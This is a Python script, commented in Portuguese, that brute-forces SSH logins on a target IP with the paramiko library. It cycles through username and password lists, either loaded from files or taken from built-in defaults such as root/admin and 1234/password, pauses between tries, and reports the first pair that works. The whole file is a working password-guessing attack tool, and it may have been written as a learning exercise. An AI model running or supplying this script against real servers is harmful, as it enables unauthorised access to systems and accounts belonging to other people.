import paramiko
import time
import argparse

# Cria o 'parser', que vai armazenar as configurações dos argumentos e o description par ao --help
parser = argparse.ArgumentParser(description="Brute force SSH script")
# Define os argumentos --users e --passwords bem como o --help deles
parser.add_argument("--users", help="Caminho para o arquivo de usuários")
parser.add_argument("--passwords", help="Caminho para o arquivo de senhas")
# Lê os argumentos passados pelo usuário e armazena no objeto args
args = parser.parse_args()

# inputs
ip_alvo = input("Insira o IP alvo: ")
porta = 22

# Lista de usuários e senhas deefault
users = ["root", "admin", "user", "guest", "test"]
passwords = ["1234", "admin", "password", "123456", "senha"]

# verifica se argumentos foram passados e substitui a default se foram
if args.users:
    try:
        with open(args.users, "r") as f:
            users = f.read().splitlines()
    except Exception as e:
        print(f"Erro lendo lista de usuários: {e}")
        print("Usando lista padrão de usuários.")
else:
    print("Usando lista padrão de usuários.")

if args.passwords:
    try:
        with open(args.passwords, "r") as f:
            passwords = f.read().splitlines()
    except Exception as e:
        print(f"Erro lendo lista de senhas: {e}")
        print("Usando lista padrão de senhas.")  
else:
    print("Usando lista padrão de senhas.")

# Loop pra gerar combinações
for user in users:
    for senha in passwords:
# SSHClient() → cria um cliente SSH
        client = paramiko.SSHClient()
# Define o que fazer com a chave do host (ignora o warning com AutoAddPolicy)
        client.set_missing_host_key_policy(paramiko.AutoAddPolicy())
# Mostra a combinação que está tentando no momento
        tentativa = str(f"{user}:{senha}")
        print(f"Tentando '{tentativa}'")
# connect(IP, usuário, senha) → tenta login com user/senha
# se acertas, para e informa login e senha que funcionaram
        try:
            client.connect(hostname=ip_alvo, port=porta, username=user, password=senha)
            print(f"Sucesso! Senha e usuário corretos: {user}:{senha}")
            client.close()
            exit()
# AuthenticationException → login falhou
        except paramiko.AuthenticationException:
            print("Falhou.")
        except paramiko.SSHException as e:
            print(f"Erro SSH: {e}")
        except Exception as e:
            if "Error reading SSH protocol banner" in str(e):
                print("O servidor fechou a conexão (possível bloqueio). Abortando.")
                exit()
            else:
                print(f"Erro: {e}")
# fehca o cliente e aguarda 'x's antes da proxima tentativa 
        finally:
            client.close()
            time.sleep(2)

#  Extras
# - Salvar arquivo com IP + Porta + combinação ou incrementar existente.